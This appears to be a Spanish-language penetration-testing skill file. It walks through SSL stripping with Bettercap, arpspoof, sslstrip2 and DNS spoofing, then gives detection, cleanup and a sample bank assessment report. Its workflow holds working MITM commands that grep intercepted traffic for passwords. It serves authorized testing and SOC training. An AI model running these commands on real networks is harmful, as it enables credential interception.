---
name: realizacion-de-ataque-ssl-stripping
description: >-
  Simula ataques de SSL stripping / degradación de HTTPS utilizando sslstrip, Bettercap
  y mitmproxy en entornos de laboratorio autorizados para probar la aplicación de HSTS,
  la validación de certificados y los mecanismos de actualización a HTTPS. Úsese al realizar
  una prueba de penetración autorizada para validar la precarga de HSTS y el manejo de
  certificados TLS, demostrar el riesgo de ataques de degradación a las partes interesadas
  o capacitar a equipos SOC para detectar indicadores de SSL stripping en el tráfico de red.
domain: cybersecurity
subdomain: network-security
tags:
- seguridad-red
- ssl-stripping
- https
- hsts
- seguridad-tls
nist_csf:
- PR.IR-01
- DE.CM-01
- ID.AM-03
- PR.DS-02
mitre_attack:
- T1046
- T1040
- T1557
- T1071
- T1573
---
# Realización de ataque SSL Stripping

## Cuándo usar

- Al probar si las aplicaciones web aplican correctamente HTTPS mediante encabezados HSTS y cadenas de redirección
- Al validar que la precarga de HSTS esté configurada correctamente y registrada en las listas de precarga de los navegadores
- Al demostrar el riesgo de HTTP en texto claro a las partes interesadas durante evaluaciones de seguridad autorizadas
- Al evaluar si las aplicaciones internas y clientes gruesos validan certificados TLS y rechazan degradaciones
- Al capacitar a equipos SOC para detectar indicadores de SSL stripping en el tráfico de red

**No usar** contra redes o aplicaciones sin autorización explícita por escrito, para interceptar credenciales reales de usuarios ni contra sistemas de producción durante el horario laboral sin aprobación de gestión de cambios.

## Requisitos previos

- Autorización por escrito que especifique las aplicaciones dentro del alcance y las técnicas de ataque aprobadas
- Bettercap 2.x o sslstrip2 instalado en la máquina atacante
- Posicionamiento ARP spoofing u otro MITM establecido (ver habilidad de ARP spoofing)
- Reenvío de IP (IP forwarding) habilitado en la máquina atacante
- Wireshark para verificar el éxito del ataque y capturar evidencia
- Cuentas de prueba (no credenciales reales de usuarios) para demostrar la intercepción de credenciales


> **Aviso legal:** Esta habilidad es únicamente para pruebas de seguridad autorizadas y fines educativos. El uso no autorizado contra sistemas que no sean de su propiedad o para los cuales no tenga permiso por escrito es ilegal y puede violar las leyes de fraude informático.

## Flujo de trabajo

### Paso 1: Establecer posición MITM

```bash
# Enable IP forwarding
sudo sysctl -w net.ipv4.ip_forward=1

# Position via ARP spoofing using Bettercap
sudo bettercap -iface eth0 -eval "set arp.spoof.targets 192.168.1.50; arp.spoof on"

# Alternatively, use arpspoof from dsniff
sudo arpspoof -i eth0 -t 192.168.1.50 -r 192.168.1.1 &
```

### Paso 2: Ejecutar SSL Stripping con Bettercap

```bash
# Start Bettercap with SSL stripping
sudo bettercap -iface eth0

# Enable ARP spoofing
> set arp.spoof.targets 192.168.1.50
> set arp.spoof.fullduplex true
> arp.spoof on

# Enable HTTP proxy with SSL stripping
> set http.proxy.sslstrip true
> set http.proxy.port 8080
> http.proxy on

# Enable network sniffer for credential capture
> set net.sniff.verbose true
> net.sniff on

# Watch for intercepted HTTP traffic (was HTTPS)
# Bettercap will show credentials and URLs in real-time
```

### Paso 3: Ejecutar SSL Stripping con sslstrip2

```bash
# Configure iptables to redirect HTTP traffic through sslstrip
sudo iptables -t nat -A PREROUTING -p tcp --destination-port 80 -j REDIRECT --to-port 10000

# Start sslstrip
sudo sslstrip2 -l 10000 -w sslstrip_log.txt

# In another terminal, monitor the log for intercepted credentials
tail -f sslstrip_log.txt | grep -i "pass\|user\|login\|email"

# sslstrip works by:
# 1. Intercepting HTTP responses containing HTTPS links
# 2. Replacing https:// with http:// in the response
# 3. Maintaining HTTPS connection to the real server
# 4. Serving downgraded HTTP to the victim
```

### Paso 4: Probar técnicas de evasión de HSTS

```bash
# Check if target has HSTS header
curl -sI https://target-app.example.com | grep -i strict-transport-security

# Check if target is on the HSTS preload list
curl -s "https://hstspreload.org/api/v2/status?domain=example.com" | python3 -m json.tool

# Test HSTS bypass via subdomain substitution
# sslstrip2 can replace URLs with similar-looking HTTP alternatives:
# https://accounts.google.com -> http://accounts.google.com (fails if HSTS)
# https://accounts.google.com -> http://accounts.google.com. (trailing dot bypass attempt)

# Bettercap HSTS bypass with DNS spoofing
sudo bettercap -iface eth0
> set arp.spoof.targets 192.168.1.50
> arp.spoof on
> set dns.spoof.domains target-app.example.com
> set dns.spoof.address 192.168.1.99
> dns.spoof on
> set http.proxy.sslstrip true
> http.proxy on

# For applications not on HSTS preload, clear HSTS cache in test browser:
# Chrome: chrome://net-internals/#hsts -> Delete domain security policies
# Firefox: Clear recent history -> Active Logins (resets HSTS)
```

### Paso 5: Validar detección y controles

```bash
# Check from victim's perspective:
# 1. Browser address bar should show http:// instead of https://
# 2. No padlock icon visible
# 3. If HSTS is effective, browser should show error and refuse connection

# Capture evidence of the downgrade
tshark -i eth0 -f "host 192.168.1.50 and port 80" \
  -T fields -e frame.time -e ip.src -e ip.dst -e http.host -e http.request.uri \
  -Y "http.request" > ssl_strip_evidence.txt

# Verify what the victim sees vs what goes to the real server
# Victim to attacker: HTTP (port 80, cleartext)
tshark -i eth0 -f "src host 192.168.1.50 and dst port 80" -c 20

# Attacker to real server: HTTPS (port 443, encrypted)
tshark -i eth0 -f "dst port 443 and dst host <real_server_ip>" -c 20

# Check IDS/SIEM for detection
# Snort rule that should detect SSL stripping indicators:
# alert tcp any any -> $HOME_NET 80 (msg:"Possible SSL Strip - Login form over HTTP";
#   flow:to_client,established; content:"type=\"password\""; nocase;
#   content:"http://"; nocase; sid:9000010;)

# Check for HSTS missing header alerts
curl -s http://target-app.example.com | grep -i "password\|login"
# If login form is served over HTTP, SSL stripping succeeded
```

### Paso 6: Limpiar e informar

```bash
# Stop SSL stripping
# In Bettercap:
> http.proxy off
> arp.spoof off
> quit

# Remove iptables rules
sudo iptables -t nat -F PREROUTING

# Disable IP forwarding
sudo sysctl -w net.ipv4.ip_forward=0

# Kill background processes
sudo killall sslstrip2 arpspoof 2>/dev/null

# Verify network is restored
ping -c 1 192.168.1.1
```

## Conceptos clave

| Término | Definición |
|---------|------------|
| **SSL Stripping** | Ataque de degradación que intercepta redirecciones HTTP a HTTPS, manteniendo conexión cifrada con el servidor mientras sirve HTTP en texto claro a la víctima |
| **HSTS (HTTP Strict Transport Security)** | Encabezado de respuesta HTTP que instruye a los navegadores a conectarse únicamente vía HTTPS durante una duración determinada, evitando SSL stripping en visitas posteriores |
| **Precarga de HSTS (Preloading)** | Envío de dominios a listas mantenidas por los navegadores que exigen HTTPS desde la primera conexión, cerrando la ventana de vulnerabilidad inicial |
| **Transparencia de certificados** | Marco público de registro para certificados TLS que permite detectar certificados mal emitidos, aunque no impide SSL stripping |
| **Contenido mixto (Mixed Content)** | Páginas web servidas sobre HTTPS que cargan recursos (scripts, imágenes) sobre HTTP, creando una vulnerabilidad parcial de degradación |
| **Upgrade-Insecure-Requests** | Directiva CSP que instruye a los navegadores a actualizar solicitudes HTTP a HTTPS, complementando HSTS contra contenido mixto |

## Herramientas y sistemas

- **Bettercap 2.x**: Framework de ataques de red con SSL stripping integrado, proxy HTTP/HTTPS y captura de credenciales
- **sslstrip2**: Herramienta dedicada de SSL stripping que degrada transparentemente HTTPS a HTTP con reescritura de URLs
- **mitmproxy**: Proxy de intercepción TLS que puede modificar encabezados de respuesta para eliminar HSTS y otros encabezados de seguridad
- **curl**: Herramienta por línea de comandos para probar encabezados HSTS, cadenas de redirección y validación de certificados
- **hstspreload.org**: Verificador público de listas de precarga HSTS para confirmar la inclusión de dominios en las bases de datos de navegadores

## Escenarios comunes

### Escenario: Prueba de implementación de HSTS en una aplicación web bancaria

**Contexto**: Un banco implementó HSTS en su portal de banca en línea (`banking.example.com`) hace seis meses y desea verificar que prevenga eficazmente el SSL stripping. La evaluación está autorizada para probar desde una estación de trabajo en la misma VLAN que el entorno de pruebas usando cuentas de prueba dedicadas.

**Enfoque**:
1. Verificar la presencia y valores del encabezado HSTS: `curl -sI https://banking.example.com | grep -i strict` revela `max-age=31536000; includeSubDomains; preload`
2. Verificar el estado de precarga HSTS: confirmado que el dominio figura en las listas de precarga de Chrome y Firefox
3. Configurar Bettercap con ARP spoofing y SSL stripping contra una estación de trabajo de prueba
4. Intentar acceder a `banking.example.com` desde la estación de prueba — Chrome rechaza la conexión con `NET::ERR_CERT_AUTHORITY_INVALID` (HSTS impide la degradación)
5. Probar con un perfil de navegador nuevo (sin caché HSTS) — sigue bloqueado porque el dominio está precargado
6. Probar la aplicación móvil del banco — la app se conecta exitosamente por HTTP (no aplica HSTS), exponiendo credenciales en texto claro
7. Probar el subdominio `api.banking.example.com` — no está en la lista de precarga; el SSL stripping tiene éxito en la primera visita antes de que el encabezado HSTS quede en caché

**Errores comunes**:
- Probar con un navegador que ya tiene HSTS en caché para el dominio objetivo y concluir que funciona, cuando un visitante primerizo podría ser vulnerable
- No probar subdominios por separado — `includeSubDomains` solo aplica después de recibir el encabezado HSTS del dominio padre
- Olvidar probar aplicaciones móviles, que pueden no respetar los encabezados HSTS en absoluto
- No comprobar contenido mixto que podría filtrar tokens de sesión incluso con HSTS habilitado

## Formato de salida

```
## SSL Stripping Assessment Report

**Test ID**: SSL-STRIP-2024-001
**Target Application**: banking.example.com
**Test Date**: 2024-03-15

### HSTS Configuration

| Property | Value | Status |
|----------|-------|--------|
| HSTS Header Present | Yes | PASS |
| max-age | 31536000 (1 year) | PASS |
| includeSubDomains | Yes | PASS |
| preload | Yes | PASS |
| In Chrome Preload List | Yes | PASS |

### SSL Stripping Test Results

| Target | Client | HSTS Status | Strip Result |
|--------|--------|-------------|--------------|
| banking.example.com | Chrome (cached) | Active | BLOCKED |
| banking.example.com | Chrome (fresh) | Preloaded | BLOCKED |
| banking.example.com | Mobile App | Not Enforced | VULNERABLE |
| api.banking.example.com | Chrome (fresh) | Not Preloaded | VULNERABLE (first visit) |

### Recommendations
1. Implement TLS certificate pinning in the mobile banking app (Critical)
2. Submit api.banking.example.com to HSTS preload list separately
3. Add Content-Security-Policy: upgrade-insecure-requests header
4. Implement certificate transparency monitoring for the domain
```
